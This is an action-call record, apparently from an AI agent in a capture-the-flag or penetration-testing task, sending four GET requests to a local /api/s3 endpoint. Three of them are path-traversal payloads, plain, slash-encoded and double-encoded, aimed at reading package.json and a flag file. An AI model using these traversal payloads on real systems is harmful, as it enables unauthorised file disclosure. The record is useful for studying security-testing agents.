# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"trav_plain","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/../package.json"},"reason":"测试 /api/s3 路径穿越（未编码）","tool_name":"do_http_request"},{"identifier":"trav_enc","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/..%2fpackage.json"},"reason":"测试 /api/s3 路径穿越（编码斜杠）","tool_name":"do_http_request"},{"identifier":"trav_double","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/%2e%2e%2f..%2fflag"},"reason":"测试 /api/s3 双重编码穿越读取 flag","tool_name":"do_http_request"},{"identifier":"gold_dir","params":{"method":"GET","url":"http://127.0.0.1:32995/api/s3/gold/"},"reason":"探测 gold bucket 目录","tool_name":"do_http_request"}],"identifier":"s3_traversal_probe"}
```

